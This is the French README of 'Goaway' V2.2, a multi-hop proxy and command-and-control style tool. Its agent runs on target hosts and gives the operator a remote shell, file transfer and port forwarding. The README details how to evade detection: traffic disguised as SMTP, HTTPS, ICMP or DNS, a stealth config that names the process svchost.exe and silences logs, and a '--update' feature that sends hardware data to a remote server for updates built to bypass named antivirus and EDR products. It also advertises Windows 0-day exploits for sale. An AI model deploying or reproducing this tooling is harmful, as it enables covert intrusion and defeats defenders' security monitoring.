# Goaway

> Un outil proxy multi-niveaux profondément développé, conçu pour les tests de pénétration et la recherche en sécurité

[English](README.md) | [中文](README_CN.md) | [Deutsch](README_DE.md) | **[Français](README_FR.md)** | [日本語](README_JP.md) | [한국어](README_KO.md) | [Русский](README_RU.md)

Goaway V2.2 est une version profondément personnalisée ayant subi plusieurs cycles de renforcement de la sécurité, d'amélioration du déguisement de protocole et d'extension de fonctionnalités. Tout en maintenant la compatibilité architecturale, il ajoute des fonctionnalités avancées telles que le déguisement de trafic SMTP, la pré-authentification HMAC-SHA256, la dérivation de clés HKDF, l'intégrité des messages CRC32, le proxy HTTP, la mise à jour automatique, etc. — adapté aux environnements avec audit de trafic et détection de sécurité plus stricts.

---

---

## Fonctionnalités

### Fonctionnalités originales

- Interface d'administration conviviale avec complétion de commandes et historique
- Gestion de topologie de nœuds claire
- Affichage riche d'informations sur les nœuds
- Connexions actives/passives entre nœuds
- Support de reconnexion entre nœuds
- Les nœuds peuvent se connecter via des proxies SOCKS5/HTTP
- Les nœuds peuvent se connecter via des tunnels SSH
- Trafic inter-nœuds sélectionnable comme TCP/WS/SMTP
- Proxy SOCKS5 multi-niveaux avec support UDP/TCP et IPv4/IPv6
- Les nœuds peuvent accéder à des hôtes arbitraires via SSH
- Shell distant
- Téléchargement de fichiers
- Mappage de ports local/distant
- Réutilisation de ports
- Démarrage/arrêt des services selon les besoins
- Authentification mutuelle entre nœuds
- Chiffrement du trafic TLS/AES-256-GCM
- Support multi-plateformes (Linux/Mac/Windows/MIPS/ARM)

### Phase d'amélioration 2

- **Déguisement de trafic SMTP** : Le trafic inter-nœuds apparaît comme des sessions mail SMTP, contournant l'audit DPI/trafic
- **Intervalle de heartbeat admin ajustable** : Paramètre `--heartbeat-interval`, par défaut 10 secondes
- **Connexion différée de l'agent** : Paramètre `--delay`, attente aléatoire 0~N secondes avant la première connexion
- **Tag de version Banner** : V2.2

### Phase d'amélioration 3

- **Pré-authentification HMAC-SHA256** : Remplace MD5, introduit l'anti-rejeu par horodatage (fenêtre ±60 secondes)
- **Dérivation de clés HKDF-SHA256** : Remplace le remplissage zéro, renforce l'espace de clés AES
- **Vérification d'intégrité des messages CRC32** : Champ Checksum ajouté à l'en-tête
- **Déguisement SMTP amélioré** : Réponses multi-lignes 250, hasard crypto/rand, randomisation des en-têtes mail, paramètres `--smtp-domain`/`--smtp-jitter`
- **Chemin WebSocket personnalisé** : Paramètres `--ws-path`/`--ws-protocol`, limite de profondeur de récursion (max 8)
- **Support de fichier de configuration YAML** : Paramètre `--config`
- **Limitation de bande passante par token bucket** : Paramètre `--bandwidth`
- **Système de journalisation structurée** : Paramètres `--log-level`/`--log-file`
- **Support de proxy HTTP** : Commande `httpproxy` avec méthode CONNECT
- **Arrêt gracieux** : Paramètre `--grace-timeout`
- **Vérification MD5 des transferts de fichiers** : Vérification automatique d'intégrité lors du téléchargement
- **Contrôle de délai du shell** : Paramètre `--shell-timeout`
- **Déguisement du nom de processus** : Paramètre `--procname`
- **Certificats TLS personnalisés** : Paramètres `--cert`/`--key`
- **SOCKS5 TCPBind** : Implémentation complète RFC 1928
- **Mise à jour automatique d'évasion** : Paramètre `--update`

### Phase d'amélioration 4

- **Protocole Trojan** : Réutilise entièrement les caractéristiques du trafic TLS/HTTPS, presque impossible à identifier par DPI, capacité de pénétration maximale pour les scénarios de pare-feu multi-niveaux
- **Protocole VMess/VLESS** : Supporte le transport TCP/WS, le chiffrement TLS, le déguisement de trafic et le multiplexage ; performance et furtivité équilibrées dans les scénarios multi-niveaux
- **Amélioration du tunnel SSH** : Cascades multi-sauts ProxyJump/ProxyCommand, transfert de ports bidirectionnel, SSH over HTTPS, authentification par certificat, multiplexage ControlMaster
- **Tunnel de niveau WireGuard** : Léger haute performance, chiffrement natif (ChaCha20-Poly1305), traversée NAT, cascade multi-niveaux de pairs
- **Tunnel de niveau IPSec (IKEv2)** : Conforme aux normes, chiffrement fort AES-256-GCM, contrôle d'accès granulaire, imbrication de tunnels multi-niveaux, détection de perte de pair/réaffectation, traversée NAT
- **Tunnel ICMP** : Scénarios extrêmes où seul ICMP est autorisé ; encapsule le trafic proxy dans les paquets ICMP Echo pour la pénétration multi-niveaux
- **Tunnel DNS** : Transfer DNS chiffré DoH/DoT + encapsulation de trafic proxy dans les paquets DNS, résolvant le détournement DNS et la pénétration de scénarios extrêmes

---

## Compilation

### Utilisation de Makefile

```bash
make              # Compiler toutes les plateformes
make linux_admin  # Compiler uniquement Linux admin
make linux_agent  # Compiler uniquement Linux agent
make windows_admin # Compiler uniquement Windows admin
make windows_agent # Compiler uniquement Windows agent
```

### Compilation manuelle

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## Utilisation

### Rôles

Goaway comprend deux rôles :

- `admin` — Le contrôleur utilisé par l'opérateur
- `agent` — Le nœud déployé sur un hôte cible

### Définitions des termes

- **Nœud** : Soit `admin`, soit `agent`
- **Mode actif** : Le nœud actuel se connecte activement à un autre nœud
- **Mode passif** : Le nœud actuel écoute sur un port spécifique, attendant qu'un autre nœud se connecte
- **Amont** : Trafic entre le nœud actuel et son nœud parent
- **Aval** : Trafic entre le nœud actuel et tous ses nœuds enfants

### Démarrage rapide

```bash
# Écoute passive admin
./goaway_admin -l 9999 -s 123

# Connexion active agent
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## Référence des paramètres

### Paramètres Admin

| Paramètre | Description |
|-----------|-------------|
| `-l` | Adresse d'écoute en mode passif `[ip]:<port>` |
| `-s` | Clé de chiffrement de communication, doit être cohérente sur tous les nœuds |
| `-c` | Adresse du nœud cible en mode actif |
| `--socks5-proxy` | Adresse du proxy SOCKS5 |
| `--socks5-proxyu` | Nom d'utilisateur du proxy SOCKS5 |
| `--socks5-proxyp` | Mot de passe du proxy SOCKS5 |
| `--http-proxy` | Adresse du proxy HTTP |
| `--down` | Type de protocole aval, par défaut raw, options : `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable` | Activer le chiffrement TLS |
| `--domain` | Nom de domaine TLS SNI / WebSocket |
| `--heartbeat` | Activer les paquets de heartbeat |
| `-smtp` | Déguisement SMTP aval (équivalent à `--down smtp`) |
| `--heartbeat-interval` | Intervalle de heartbeat en secondes (par défaut 10, utiliser avec `--heartbeat`) |
| `--cert` | Chemin du fichier de certificat TLS |
| `--key` | Chemin du fichier de clé TLS |
| `--smtp-domain` | Domaine SMTP pour le déguisement |
| `--smtp-jitter` | Jitter d'envoi SMTP en ms (par défaut 60) |
| `--ws-path` | Chemin de mise à niveau WebSocket (par défaut `/api/v1/stream`) |
| `--ws-protocol` | Sous-protocole WebSocket |
| `--config` | Chemin du fichier de configuration YAML |
| `--bandwidth` | Limite de bande passante (ex. `100KB`, `1MB`) |
| `--log-level` | Niveau de journal : silent/error/warn/info/debug |
| `--log-file` | Chemin du fichier de journal |
| `--grace-timeout` | Délai d'arrêt gracieux en secondes (par défaut 5) |
| `--update` | Activer la mise à jour auto VIP evasion |
| `--trojan-pass` | Mot de passe du protocole Trojan |
| `--trojan-sni` | Domaine TLS SNI Trojan |
| `--vmess-uuid` | UUID du protocole VMess |
| `--vmess-alterid` | Alter ID VMess (par défaut 0) |
| `--vmess-security` | Sécurité VMess : aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | UUID du protocole VLESS |
| `--vless-flow` | Contrôle de flux VLESS (ex. xtls-rprx-vision) |
| `--ssh-proxyjump` | Chaîne SSH ProxyJump (user@host:port,...) |
| `--ssh-over-https` | Encapsuler SSH dans un tunnel HTTPS |
| `--ssh-cert` | Chemin du fichier de certificat SSH |
| `--ssh-mux` | Activer le multiplexage SSH ControlMaster |
| `--wg-privatekey` | Clé privée WireGuard |
| `--wg-publickey` | Clé publique du pair WireGuard |
| `--wg-endpoint` | Adresse du point de terminaison du pair WireGuard |
| `--wg-allowedips` | IPs autorisées WireGuard (par défaut 0.0.0.0/0) |
| `--wg-listenport` | Port d'écoute local WireGuard |
| `--wg-keepalive` | Intervalle keepalive WireGuard en secondes (par défaut 25) |
| `--ipsec-presharedkey` | Clé pré-partagée IPSec |
| `--ipsec-leftcert` | Chemin du certificat gauche IPSec |
| `--ipsec-rightcert` | Chemin du certificat droit IPSec |
| `--ipsec-ike` | Proposition IKE IPSec (par défaut aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | Proposition ESP IPSec (par défaut aes256gcm16-sha2_256) |
| `--icmp-server` | Adresse du serveur de tunnel ICMP |
| `--icmp-size` | Taille des paquets de tunnel ICMP (par défaut 1024) |
| `--dns-domain` | Nom de domaine du tunnel DNS |
| `--dns-doh` | Utiliser DNS over HTTPS |
| `--dns-dot` | Utiliser DNS over TLS |
| `--dns-upstream` | Adresse du serveur amont DNS |

### Paramètres Agent

| Paramètre | Description |
|-----------|-------------|
| `-l` | Adresse d'écoute en mode passif `[ip]:<port>` |
| `-s` | Clé de chiffrement de communication |
| `-c` | Adresse du nœud cible en mode actif |
| `--socks5-proxy` | Adresse du proxy SOCKS5 |
| `--socks5-proxyu` | Nom d'utilisateur du proxy SOCKS5 |
| `--socks5-proxyp` | Mot de passe du proxy SOCKS5 |
| `--http-proxy` | Adresse du proxy HTTP |
| `--reconnect` | Intervalle de reconnexion en secondes |
| `--rehost` | Adresse IP de réutilisation de port |
| `--report` | Numéro de port de réutilisation de port |
| `--up` | Type de protocole amont, par défaut raw, options : `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--down` | Type de protocole aval, par défaut raw, options : `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs` | Encodage du shell, par défaut utf-8, option : gbk |
| `--tls-enable` | Activer le chiffrement TLS |
| `--domain` | Nom de domaine TLS SNI / WebSocket |
| `-smtp` | Déguisement SMTP amont (équivalent à `--up smtp`) |
| `--delay` | Délai aléatoire 0~N secondes avant la première connexion |
| `--cert` | Chemin du fichier de certificat TLS |
| `--key` | Chemin du fichier de clé TLS |
| `--smtp-domain` | Domaine SMTP pour le déguisement |
| `--smtp-jitter` | Jitter d'envoi SMTP en ms (par défaut 60) |
| `--ws-path` | Chemin de mise à niveau WebSocket (par défaut `/api/v1/stream`) |
| `--ws-protocol` | Sous-protocole WebSocket |
| `--config` | Chemin du fichier de configuration YAML |
| `--bandwidth` | Limite de bande passante (ex. `100KB`, `1MB`) |
| `--log-level` | Niveau de journal : silent/error/warn/info/debug |
| `--log-file` | Chemin du fichier de journal |
| `--grace-timeout` | Délai d'arrêt gracieux en secondes (par défaut 5) |
| `--shell-timeout` | Délai d'expiration de commande shell en secondes (0=illimité) |
| `--procname` | Déguisement du nom de processus |
| `--update` | Activer la mise à jour auto VIP evasion |
| `--trojan-pass` | Mot de passe du protocole Trojan |
| `--trojan-sni` | Domaine TLS SNI Trojan |
| `--vmess-uuid` | UUID du protocole VMess |
| `--vmess-alterid` | Alter ID VMess (par défaut 0) |
| `--vmess-security` | Sécurité VMess : aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | UUID du protocole VLESS |
| `--vless-flow` | Contrôle de flux VLESS (ex. xtls-rprx-vision) |
| `--ssh-proxyjump` | Chaîne SSH ProxyJump (user@host:port,...) |
| `--ssh-over-https` | Encapsuler SSH dans un tunnel HTTPS |
| `--ssh-cert` | Chemin du fichier de certificat SSH |
| `--ssh-mux` | Activer le multiplexage SSH ControlMaster |
| `--wg-privatekey` | Clé privée WireGuard |
| `--wg-publickey` | Clé publique du pair WireGuard |
| `--wg-endpoint` | Adresse du point de terminaison du pair WireGuard |
| `--wg-allowedips` | IPs autorisées WireGuard (par défaut 0.0.0.0/0) |
| `--wg-listenport` | Port d'écoute local WireGuard |
| `--wg-keepalive` | Intervalle keepalive WireGuard en secondes (par défaut 25) |
| `--ipsec-presharedkey` | Clé pré-partagée IPSec |
| `--ipsec-leftcert` | Chemin du certificat gauche IPSec |
| `--ipsec-rightcert` | Chemin du certificat droit IPSec |
| `--ipsec-ike` | Proposition IKE IPSec (par défaut aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | Proposition ESP IPSec (par défaut aes256gcm16-sha2_256) |
| `--icmp-server` | Adresse du serveur de tunnel ICMP |
| `--icmp-size` | Taille des paquets de tunnel ICMP (par défaut 1024) |
| `--dns-domain` | Nom de domaine du tunnel DNS |
| `--dns-doh` | Utiliser DNS over HTTPS |
| `--dns-dot` | Utiliser DNS over TLS |
| `--dns-upstream` | Adresse du serveur amont DNS |

---

## Déguisement de trafic SMTP

### Comment ça fonctionne

Le trafic TCP inter-nœuds apparaît comme des sessions mail SMTP sur le réseau, ce qui le rend plus susceptible de passer l'audit DPI, de trafic ou les dispositifs de sécurité comme "activité mail normale".

| Phase | Description |
|-------|-------------|
| Handshake | Le serveur envoie `220 ... ESMTP`, le client envoie `EHLO <random>`, le serveur répond avec `250-XXX` multi-lignes |
| Chaque message | `MAIL FROM` / `RCPT TO` / `DATA`, le corps a un sujet aléatoire + base64(payload), terminé par `\r\n.\r\n` |
| Timing | Délai aléatoire 0~N ms avant l'envoi (`--smtp-jitter`), brisant les modèles de timing |

### Notes d'utilisation

Admin et Agent **doivent tous deux utiliser SMTP** (vous ne pouvez pas mélanger SMTP à une extrémité avec raw à l'autre).

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### Paramètres d'amélioration SMTP

```bash
# Domaine mail personnalisé
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# Plage de jitter d'envoi personnalisée
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**Config YAML** : `config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## Mise à jour automatique d'évasion VIP

Lorsque le paramètre `--update` est activé, il envoie automatiquement les informations matérielles avec permission de mise à jour VIP evasion au serveur de mise à jour de version VIP evasion en temps réel. Il peut télécharger des mises à jour qui contournent la détection par les logiciels de sécurité tels que Falcon, FireEye, Trend Micro, Kaspersky, etc.

```bash
# Utiliser le serveur de mise à jour par défaut
./goaway_agent --update

./goaway_admin --update 
```

---

## Fonctionnalités de sécurité

### Protocole Trojan

Réutilise entièrement les caractéristiques du trafic TLS/HTTPS, le rendant presque impossible à identifier par DPI. Trojan utilise un hachage de mot de passe SHA224 pour l'authentification, et le trafic apparaît comme du HTTPS standard.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**Config YAML** : `config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### Protocole VMess/VLESS

VMess prend en charge le chiffrement AES-128-GCM/Chacha20-Poly1305. VLESS repose sur le chiffrement TLS externe, léger et efficace.

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**Config YAML** : `config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### Amélioration du tunnel SSH

Prend en charge les cascades multi-sauts ProxyJump, SSH over HTTPS, l'authentification par certificat et le multiplexage ControlMaster.

```bash
# Cascades multi-sauts ProxyJump
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# Authentification par certificat + multiplexage
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**Config YAML** : `config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### Tunnel de niveau WireGuard

Léger haute performance, chiffrement natif ChaCha20-Poly1305, forte capacité de traversée NAT.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**Config YAML** : `config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### Tunnel de niveau IPSec (IKEv2)

Requis pour les scénarios de conformité, prend en charge le chiffrement fort AES-256-GCM, la détection de perte de pair/réaffectation et la traversée NAT.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**Config YAML** : `config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### Tunnel ICMP

Scénarios extrêmes où seul ICMP est autorisé ; encapsule le trafic proxy dans les paquets ICMP Echo.

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**Config YAML** : `config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### Tunnel DNS

Prend en charge le transfert DNS chiffré DoH/DoT et l'encapsulation de trafic proxy dans les paquets DNS.

```bash
# Tunnel DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# DNS chiffré DoH
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# DNS chiffré DoT
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**Config YAML** : `config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### Pré-authentification HMAC-SHA256

Remplace l'authentification MD5 originale par HMAC-SHA256 générant des tokens d'authentification de 32 octets, et introduit des horodatages de 8 octets pour la protection anti-rejeu (fenêtre ±60 secondes).

### Dérivation de clés HKDF-SHA256

La dérivation de clés AES est passée du remplissage zéro à HKDF-SHA256, utilisant `goaway-aes-key` comme sel et `V2.2` comme paramètre info, renforçant considérablement l'espace de clés.

### Intégrité des messages CRC32

L'en-tête du message inclut un champ Checksum, calculé lors de `ConstructData` et vérifié lors de `DeconstructData`, assurant l'intégrité du message.

### Certificats TLS personnalisés

Prend en charge les certificats TLS personnalisés au lieu de ceux générés dynamiquement, améliorant la furtivité :

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**Config YAML** : `config/smtp_tls.yaml` (inclut un exemple de configuration TLS)

---

## Réutilisation de ports

### Mode SO_REUSEPORT/SO_REUSEADDR

Prend principalement en charge Windows et macOS. Linux peut également fonctionner mais avec plus de restrictions.

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**Config YAML** : `config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### Mode IPTABLES

Linux uniquement, nécessite des privilèges root.

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# Activer les règles de réutilisation de ports
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# Désactiver les règles de réutilisation de ports
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## Construction d'un réseau multi-niveaux

```bash
# Étape 1 : Admin écoute
./goaway_admin -l 9999 -s 123

# Étape 2 : Agent-1 se connecte à Admin
./goaway_agent -c 127.0.0.1:9999 -s 123

# Étape 3 : Agent-2 écoute passivement
./goaway_agent -l 10000 -s 123

# Étape 4 : Dans la console Admin, ajouter Agent-2 au réseau
# Tapez : use 0 -> connect <agent2_ip>:10000

# Étape 5 : Ou faire écouter Agent-1 sur un nouveau port
# Tapez : use 0 -> listen -> sélectionnez 1.Normal Passive -> entrez 10001

# Étape 6 : Agent-3 se connecte à Agent-1
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## Exemples d'utilisation complets

### SMTP + TLS + Heartbeat

```bash
# Admin (écoute sur 1592, clé 123, SMTP + TLS + heartbeat)
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent (connexion à 192.168.1.100:1592, délai 0~120 secondes avant connexion)
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + Chemin personnalisé + Limite de bande passante

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**Config YAML** : `config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### Configuration de pénétration furtive

```bash
# Déguisement de processus + connexion différée + journalisation silencieuse
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**Config YAML** : `config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### Configuration de chaîne de proxy

```bash
# Connexion via proxy SOCKS5
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**Config YAML** : `config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### Configuration réseau multi-niveaux

**Config YAML** : `config/multi_hop.yaml` / `config/basic.yaml`

```bash
# Admin avec configuration de base
./goaway_admin --config config/basic.yaml

# Agent avec configuration multi-sauts
./goaway_agent --config config/multi_hop.yaml
```

### Aperçu des fichiers de configuration YAML

Tous les fichiers de configuration se trouvent dans le répertoire `config/`, chargés avec le paramètre `--config` :

| Fichier config | Description | Rôle |
|----------------|-------------|------|
| `config/basic.yaml` | Configuration Admin/Agent de base | Admin |
| `config/smtp_tls.yaml` | Configuration SMTP + TLS + heartbeat | Admin/Agent |
| `config/websocket.yaml` | Chemin WebSocket personnalisé + limite de bande passante | Admin/Agent |
| `config/trojan.yaml` | Configuration du protocole Trojan | Admin/Agent |
| `config/vmess.yaml` | Configuration du protocole VMess | Agent |
| `config/vless.yaml` | Configuration du protocole VLESS | Agent |
| `config/ssh_tunnel.yaml` | Configuration du tunnel SSH | Agent |
| `config/wireguard.yaml` | Configuration du tunnel WireGuard de niveau 3 | Admin/Agent |
| `config/ipsec.yaml` | Configuration du tunnel IPSec (IKEv2) | Admin/Agent |
| `config/icmp.yaml` | Configuration du tunnel ICMP | Admin/Agent |
| `config/dns.yaml` | Configuration du tunnel DNS (avec DoH/DoT) | Agent |
| `config/multi_hop.yaml` | Configuration multi-sauts protocoles mixtes | Admin/Agent |
| `config/stealth.yaml` | Configuration furtive (déguisement + délai + silencieux) | Agent |
| `config/port_reuse.yaml` | Configuration de réutilisation de ports | Agent |
| `config/proxy_chain.yaml` | Configuration de chaîne de proxy SOCKS5/HTTP | Agent |

```yaml
# Exemple config/basic.yaml
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## Référence des commandes

### Commandes du panneau principal

| Commande | Description |
|----------|-------------|
| `help` | Afficher l'aide |
| `detail` | Afficher les détails des nœuds connectés |
| `topo` | Afficher la topologie des nœuds |
| `use <id>` | Sélectionner le nœud cible |
| `exit` | Quitter Goaway |

### Commandes du panneau de nœud

| Commande | Description |
|----------|-------------|
| `help` | Afficher l'aide |
| `status` | Afficher l'état du nœud (socks/forward/backward) |
| `listen` | Démarrer l'écoute de port sur le nœud actuel |
| `addmemo <string>` | Ajouter une note au nœud actuel |
| `delmemo` | Supprimer la note du nœud actuel |
| `ssh <ip:port>` | Démarrer SSH via le nœud actuel |
| `shell` | Démarrer un shell interactif sur le nœud actuel |
| `socks <lport> [user] [pass]` | Démarrer un serveur SOCKS5 |
| `stopsocks` | Arrêter les services SOCKS5 |
| `httpproxy <lport>` | Démarrer un proxy HTTP |
| `connect <ip:port>` | Se connecter à un nouveau nœud |
| `sshtunnel <ip:sshport> <agent port>` | Utiliser un tunnel SSH pour ajouter un nœud à la topologie |
| `upload <local> <remote>` | Télécharger un fichier vers le nœud actuel |
| `download <remote> <local>` | Télécharger un fichier depuis le nœud actuel |
| `forward <lport> <ip:port>` | Transférer le port local vers un ip:port distant spécifique |
| `stopforward` | Arrêter les services de transfert |
| `backward <rport> <lport>` | Transférer le port distant (agent) vers le port local (admin) |
| `stopbackward` | Arrêter les services de transfert inverse |
| `shutdown` | Terminer le nœud actuel |
| `back` | Revenir au panneau parent |
| `exit` | Quitter Goaway |

---

## Mécanisme de reconnexion

- Les nœuds démarrés en mode actif sans `--reconnect` se déconnecteront activement lorsque le nœud parent sera hors ligne
- Les nœuds avec `--reconnect` défini tenteront de se reconnecter à l'intervalle spécifié
- Les nœuds démarrés en mode passif ne se déconnecteront pas activement ; ils réécouteront sur le port spécifié
- Lors de la reconnexion, connectez-vous toujours au **nœud tête** de la branche manquante

---

## Notes importantes

1. **Cohérence TLS** : Admin et Agent doivent tous deux activer ou désactiver `--tls-enable`
2. **Cohérence SMTP** : Les deux extrémités doivent cohéremment choisir SMTP ou raw ; le mélange n'est pas autorisé
3. **Nom de domaine** : Le `--domain` de l'agent doit être l'IP ou le nom de domaine de l'Admin (pour TLS SNI)
4. **Nettoyage IPTABLES** : `kill -9` ne peut pas nettoyer automatiquement les règles iptables ; exécutez manuellement `reuse.py --stop`
5. **Nœud hors ligne** : Lorsqu'un nœud est hors ligne, tous les services socks/forward/backward associés sont arrêtés de force
6. **Vérification des fichiers** : Les fichiers uploadés/téléchargés sont automatiquement vérifiés avec des contrôles d'intégrité MD5
7. **Déguisement de processus** : `--procname` peut modifier le nom de processus affiché pour une furtivité accrue

---

## Architecture technique

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│(Contrôleur) │         │   (Nœud)    │         │ (Nœud enfant)│
└─────────────┘         └─────────────┘         └─────────────┘
```

### Modules principaux

| Module | Chemin | Description |
|--------|--------|-------------|
| Chiffrement AES-256-GCM | `crypto/aes.go` | Dérivation de clés HKDF-SHA256 + chiffrement/déchiffrement AES-GCM |
| Compression Gzip | `crypto/gzip.go` | Compression/décompression de données |
| Pré-authentification | `share/preauth.go` | HMAC-SHA256 + anti-rejeu par horodatage |
| Protocole de communication | `protocol/` | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| Proxy SOCKS5 | `admin/handler/socks.go` + `agent/handler/socks.go` | Implémentation complète RFC 1928 |
| Proxy HTTP | `admin/handler/httpproxy.go` | Support de la méthode CONNECT |
| Gestion de topologie | `admin/topology/topology.go` | Topologie arborescente des nœuds |
| Réutilisation de ports | `agent/initial/method.go` | SO_REUSEPORT + IPTABLES |
| Mise à jour d'évasion VIP | `share/updater.go` | Vérification de mise à jour d'évasion VIP |
| Configuration | `share/config.go` | Analyse de configuration YAML |
| Journalisation | `share/logger.go` | Journalisation structurée |
| Contrôle de bande passante | `share/ratelimit.go` | Limitation de débit par token bucket |
| Déguisement de processus | `share/stealth.go` | Modification du nom de processus |

---

# Comment activer la mise à jour automatique d'évasion VIP

Lorsque le paramètre `--update` est activé, il envoie automatiquement les informations matérielles avec permission de mise à jour VIP evasion au serveur de mise à jour de version VIP evasion en temps réel. Il peut télécharger des mises à jour qui contournent la détection par les logiciels de sécurité tels que Falcon, FireEye, Trend Micro, Kaspersky, etc.

- Pour les demandes de nouvelles fonctionnalités, contactez `RutgerFlohil1@gmail.com`
- Pour activer l'accès à la mise à jour d'évasion VIP, contactez `RutgerFlohil1@gmail.com`
- Pour les outils C2, les exploits 0day Windows, contactez `RutgerFlohil1@gmail.com`
